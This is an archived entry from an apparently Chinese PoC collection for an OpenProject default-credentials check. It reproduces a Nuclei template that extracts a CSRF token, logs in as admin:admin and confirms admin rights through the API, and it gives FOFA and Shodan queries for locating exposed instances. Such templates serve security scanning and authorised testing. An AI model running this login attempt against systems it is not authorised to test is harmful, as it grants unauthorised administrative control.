---
title: 'openproject-default-login: OpenProject - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OpenProject
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openproject-default-login.yaml
biupoc_url: https://poc.biu.life/ti/TnWOxanl0Tz75bcUgRBxKgBzKEKXMlwxmwvldHmZes6pP6ocKe4VD9NcDaQ8ZQVuiEcBOlxXoqll4Xn0g5a_s-pWKlEEElRxaAV7pZ3Md9c
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openproject-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/openproject-default-admin-credentials_29086
- https://www.openproject.org/docs/installation-and-operations/installation/manual/
- https://www.openproject.org/docs/installation-and-operations/installation/docker-compose/
- https://forum.cloudron.io/topic/7156/getting-an-admin-user-for-openproject
- https://github.com/opf/openproject-docker-compose/issues/101
- https://s4e.io/tools/openproject-default-admin-credentials-scanner
- https://www.openproject.org/docs/installation-and-operations/installation/docker/
- https://cve.imfht.com/poc_detail/5037b771081df026e87ee12272eab011316b57f5
---

# openproject-default-login: OpenProject - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TnWOxanl0Tz75bcUgRBxKgBzKEKXMlwxmwvldHmZes6pP6ocKe4VD9NcDaQ8ZQVuiEcBOlxXoqll4Xn0g5a_s-pWKlEEElRxaAV7pZ3Md9c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenProject
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected OpenProject was found using the default administrator credentials admin:admin. An attacker could gain full administrative control, including user management, project data, and system configuration.

## PoC

```yaml
id: openproject-default-login

info:
  name: OpenProject - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected OpenProject was found using the default administrator credentials admin:admin. An attacker could gain full administrative control, including user management, project data, and system configuration.
  reference:
    - https://www.openproject.org/docs/installation-and-operations/installation/manual/
    - https://www.openproject.org/docs/api/introduction/
    - https://github.com/opf/openproject
  metadata:
    max-request: 3
    verified: true
    fofa-query: app="OpenProject"
    shodan-query: http.title:"OpenProject"
  tags: openproject,default-login,auth,misconfig

variables:
  username: "admin"
  password: "admin"

flow: http(1) && http(2) && http(3)

http:
  - raw:
      - |
        GET /login HTTP/1.1
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: csrf_token
        part: body
        group: 1
        regex:
          - '<meta name="csrf-token" content="([^"]+)"'
        internal: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 && contains(body, "OpenProject")'
        internal: true

  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        authenticity_token={{url_encode(csrf_token)}}&username={{username}}&password={{password}}&login=Sign+in

    redirects: true
    max-redirects: 3

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 302'
        internal: true

  - raw:
      - |
        GET /api/v3/users/me HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "\"_type\":\"User\"", "\"admin\":true", "\"login\":\"admin\"")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a00483046022100bf1342aefce93ed830382d1d2b9cddfd969cf0c9550c6c50cf8daa9d7b3a9d09022100c9f8c1d8ba6cb07a232c67a878ceea2096d4f4527468cba2174c73d652b0a518:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_openproject-default-login-openproject-default-admin-credentials.yaml`](../../pocs/2026/2026_openproject-default-login-openproject-default-admin-credentials.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openproject-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/openproject-default-admin-credentials_29086
- https://www.openproject.org/docs/installation-and-operations/installation/manual/
- https://www.openproject.org/docs/installation-and-operations/installation/docker-compose/
- https://forum.cloudron.io/topic/7156/getting-an-admin-user-for-openproject
- https://github.com/opf/openproject-docker-compose/issues/101
- https://s4e.io/tools/openproject-default-admin-credentials-scanner
- https://www.openproject.org/docs/installation-and-operations/installation/docker/
- https://cve.imfht.com/poc_detail/5037b771081df026e87ee12272eab011316b57f5
